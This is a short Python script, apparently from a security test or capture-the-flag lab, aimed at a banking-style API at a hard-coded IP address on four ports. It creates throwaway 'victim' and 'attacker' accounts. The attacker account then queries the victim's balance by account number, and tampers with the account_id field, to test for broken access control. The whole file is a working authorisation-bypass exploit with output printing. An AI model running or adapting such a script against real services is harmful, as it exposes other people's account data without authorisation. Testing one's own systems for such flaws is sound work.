import sys, json, random
from vbclient import VB
def mk(base):
    vb = VB(base); vb.handshake()
    u = 'sayf%d' % random.randint(100000, 999999)
    mob = '01' + ''.join(random.choice('0123456789') for _ in range(9))
    vb.post('register', {'username': u, 'email': u+'@t.local', 'mobile': mob, 'password': 'Passw0rd123!'})
    vb.post('login', {'email': u+'@t.local', 'password': 'Passw0rd123!'})
    return vb, vb.get('profile')['profile']

for p in [9801,9802,9803,9804]:
    base='http://114.130.241.153:%d'%p
    # victim account
    vvb, vic = mk(base)
    # attacker
    avb, atk = mk(base)
    ed = avb.st.get('edition')
    # attacker checks victim's balance
    x = avb.post('balance/check', {'account_no': vic['account_no']})
    # also try account_id field and array tricks
    y = avb.post('balance/check', {'account_no': vic['account_no'], 'account_id': vic['account_id']})
    print(f'{ed}: other-acct -> {json.dumps({k:x.get(k) for k in ("ok","error","balance","attempts_remaining","_status")})}')
    print(f'      +account_id -> {json.dumps({k:y.get(k) for k in ("ok","error","balance","attempts_remaining","_status")})}')
